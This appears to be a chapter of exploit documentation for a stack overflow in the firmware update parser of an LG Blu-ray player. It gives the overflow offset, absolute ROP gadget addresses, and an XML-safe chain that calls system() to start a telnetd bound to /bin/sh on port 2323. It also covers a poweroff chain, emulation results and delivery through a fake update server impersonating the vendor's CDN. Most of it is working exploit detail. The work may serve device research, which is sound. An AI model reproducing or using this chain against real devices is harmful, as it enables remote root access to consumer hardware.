# 04 — Update parser, XML constraints and the A-build ROP

This is the technical core of the working shell. All addresses are for the **A build of firmware
BD9.748.00** (the live update application, ~21 MB `bdpprog`, libc base `0x408fe000`). The B build is a
different binary and is documented at the end as history.

## 1. Update protocol (BE/FE)

The player checks `acdnus.lge.com` over HTTP/80 and sends base64 XML to:

- `/servlet/CdnCheckBEInfoCmd.cbec` — main firmware (BE);
- `/servlet/CdnCheckFEInfoCmd.cfec` — loader (FE).

BE response fields: `REQ_ID`, `RESULT_CD`, `MSG`, `IMAGE_URL`, `UPDATE_CNT`, `IMAGE_SIZE`,
`IMAGE_DIR`, `IMAGE_NAME`, `IMAGE_REV`, `IMAGE_VER`, `CDN_URL`.

- `RESULT_CD=900` + `UPDATE_CNT > 0` enters the copy branch.
- `UPDATE_CNT=0` returns before `IMAGE_SIZE`; the normal boot check and the `safe` mode do **not** touch
  the vulnerable copy.
- `IMAGE_SIZE` is copied with `c_strncpy(dst, src, strlen(src))`; the destination is a 40-byte stack
  buffer and there is no clamp. This is the overflow.

The A parser geometry (confirmed in Ghidra and Unicorn):

| Item | A build |
|---|---|
| Parser | `netupt_op_parse_response_be_data` (~`0x86c4xx`, Thumb) |
| `IMAGE_SIZE` copy | `0x86c638` → `r7+0x10` |
| Saved PC | `r7+0x34` → payload offset **36** |
| Epilogue | `0x86c78e`: `mov sp, r7 ; add sp, #0x2c ; pop {r4, r7, pc}` |
| Digits-only helper after the copy | `0x86c310` (returns immediately for `'A'`) |

The payload layout is `36 × filler + first gadget + chain`; the chain data starts at `r7+0x38`.

## 2. XML/Expat constraint

`IMAGE_SIZE` is character data parsed by **Expat** (`XML_Parse`) inside the A `bdpprog`. Expat:

- validates UTF-8;
- rejects NUL and control bytes;
- rejects `&#0;`/`&#11;` (invalid character references);
- `&#x99;` is accepted but becomes the UTF-8 sequence `C2 99`, not the raw byte `0x99`.

Therefore every 4-byte ROP word must be a valid XML-safe UTF-8 sequence with **no `& < >`**. Shellcode
is not viable (it contains zeros). The chain uses existing code, and values that contain unsafe bytes
are computed with an adder.

The final payload has **no entities at all**, so Expat delivers `IMAGE_SIZE` in **one**
character-data callback. The earlier 392-byte chain used `&lt;` and produced five callbacks
(`201,1,76,1,82`), which risked truncation; the final 416-byte chain eliminates it.

## 3. A-build primitives

All addresses below are absolute for base `0x408fe000` and were verified in the binary:

| Use | Address | Instruction |
|---|---|---|
| `POP5` | `0x4091d448` | `pop {r3,r4,r5,r6,r7,pc}` |
| `STORE` | `0x4092c764` | `str r6,[r5] ; pop {r3,r4,r5,r6,r7,pc}` |
| `ZERO` | `0x4098c624` | `mov r3,#0 ; str r4,[r0] ; stmib r0,{r3,r5} ; str r3,[r0,#12] ; str r3,[r0,#16] ; str r3,[r0,#20] ; pop {r4,r5,r6,r7,r8,pc}` |
| `MOVR0` | `0x4092bce0` | `mov r0,r5 ; pop {r3,r4,r5,r6,r7,pc}` |
| `LDRR0` | `0x4092c948` | `ldr r0,[sp,#4] ; add sp,sp,#12 ; pop {pc}` |
| `BLX` | `0x409ecc7c` | `blx r3 ; pop {r3,pc}` |
| `ADDER` | `0x404aa0cc` | in `libxml2`: `add r3,r4,r3 ; add r4,r4,r2 ; str r5,[r0] ; stmib r0,{r3,r4} ; pop {r4,r5,r6,pc}` |
| `system` | `0x40933214` | computed as `0x20207235 + 0x2072bfdf` (both XML-safe) |
| `POWER_OFF` | `0x4321fedc` | computed as `0x2062205e + 0x22bfde7e` |
| scratch | `0x40a2c230` / `0x40a2c450` | anonymous RWX page `0x40a2a000–0x40a2d000` |

The scratch addresses are UTF-8-safe (`0x40a2c450` → `50 c4 a2 40`, valid). The command is stored at
`0x40a2c450`; the ZERO gadget clears `CMD+40` before the stores.

## 4. Chain 1 — `system("/usr/sbin/telnetd ...")`

The final chain is built in `poc/rop_a_telnetd.py`. Structure:

1. `POP5` sets `r5 = CMD+36`; `MOVR0` sets `r0 = CMD+36`; `ZERO` writes 0 at `CMD+40`.
2. Ten `STORE` gadgets write the 40-byte command `"/usr/sbin/telnetd -l /bin/sh -p 2323 -F"` plus a
   trailing space into `0x40a2c450`.
3. `MOVR0` sets `r0 = SCRATCH`; `ADDER` computes `r3 = system` from the two XML-safe addends.
4. `LDRR0` loads `r0 = CMD`; `BLX` calls `system`.
5. `system()` blocks because `telnetd` runs `-F`; the update app stays frozen while 2323 serves the
   shell.

The command is 40 bytes (padded with a space); `ZERO` puts the NUL. The payload is **416 bytes / 95
words**; every word is valid UTF-8 with no XML specials.

## 5. Chain 2 — poweroff oracle

`poc/rop_a_poweroff.py` builds a 136-byte chain that calls the kernel `reboot` path with:

```text
r0 = 0xfee1dead
r1 = 0x28121969
r2 = 0x4321fedc
r7 = 88  (__NR_reboot)
```

It is an oracle: if the TV powers off, the base/chain/XML pipeline is correct and only the shell
command is wrong. It was validated in Unicorn and is useful for debugging a new unit without guessing.

## 6. Offline validation

`poc/flow_unicorn_test.py` loads the real A `bdpprog` at `0x8000`, libc at `0x408fe000` and libxml2 at
`0x4045d000`, then:

1. parses the served XML with the real Expat and compares the `IMAGE_SIZE` character data byte-for-byte
   with the payload (416 bytes, one callback);
2. calls the real libc `strncpy` with `n = len(payload)` into `r7+0x10`, exactly like the parser;
3. verifies the saved PC at `r7+0x34` is `0x4091d448`;
4. calls the digits-only helper `0x86c310` (returns 0);
5. executes the real Thumb epilogue `0x86c78e`;
6. follows the chain to `system()` (or the poweroff `svc`) and verifies the arguments.

Observed results:

```text
system:   HIT system r0=0x40a2c450 r3=0x40933214, command exact and NUL
poweroff: svc r0=0xfee1dead r1=0x28121969 r2=0x4321fedc r7=88
Expat:    IMAGE_SIZE = 416 bytes, 1 callback
```

The test requires the extracted binaries; they are not in this repository. Set `BDPP`, `LIBC`, `XML2`
environment variables (see `poc/README.md`).

## 7. Response XML and fake CDN

The fake CDN returns a base64-wrapped XML document. The relevant part is:

```xml
<IMAGE_SIZE>...416 bytes of XML-safe UTF-8 payload...</IMAGE_SIZE>
```

The payload contains the ROP; the other fields (`IMAGE_URL`, `CDN_URL`, etc.) can use TEST-NET URLs in
the public PoC. The fake CDN reads `poc/rop_stack_response.xml` per request (the public file is a
sample; generate your own with `rop_a_telnetd.py`). The player only needs `RESULT_CD=900` and
`UPDATE_CNT>0` to reach the copy. See `docs/05` for the network path.

## 8. B-build history (not the live shell)

The B build (`extraido-B/usr/local/bin/bdpprog`, ~2.75 MB) was the initial target:

- parser `0x11c240`; `IMAGE_SIZE` at `r7+0x14`; saved LR at `r7+0x3c` → offset **40**;
- epilogue `0x11c55e`;
- model libc base `0x4048d000` from loader-order spans; a `popen` chain was built and validated in
  Unicorn (`HIT POPEN`), but the live update UI is the A build. Four B-payload fetches produced no port.
- The wrong B base landed inside the A `libxml2` (`0x4045d000–0x4057a000`), which is why the live test
  froze/crashed.

The B chain and the old `popen`/`execve` work are kept only as historical context in
`poc/netupt_unicorn_b.py` and the internal notes. Do not mix B addresses with the A build.

## 9. Why the XML-safe chain matters

A naive ROP would put `system` (`0x40933214`, containing `0x14` control byte) directly in the payload;
Expat would reject it. The final chain avoids every unsafe byte:

- the command is ASCII;
- the gadget addresses were selected to be valid UTF-8;
- `system` and `POWER_OFF` are computed by the `libxml2` adder;
- the ZERO gadget clears the command terminator;
- there are no `& < >` entities, so the parser callback is a single buffer.

This is the main engineering trick of the exploit and the reason it survives real Expat.
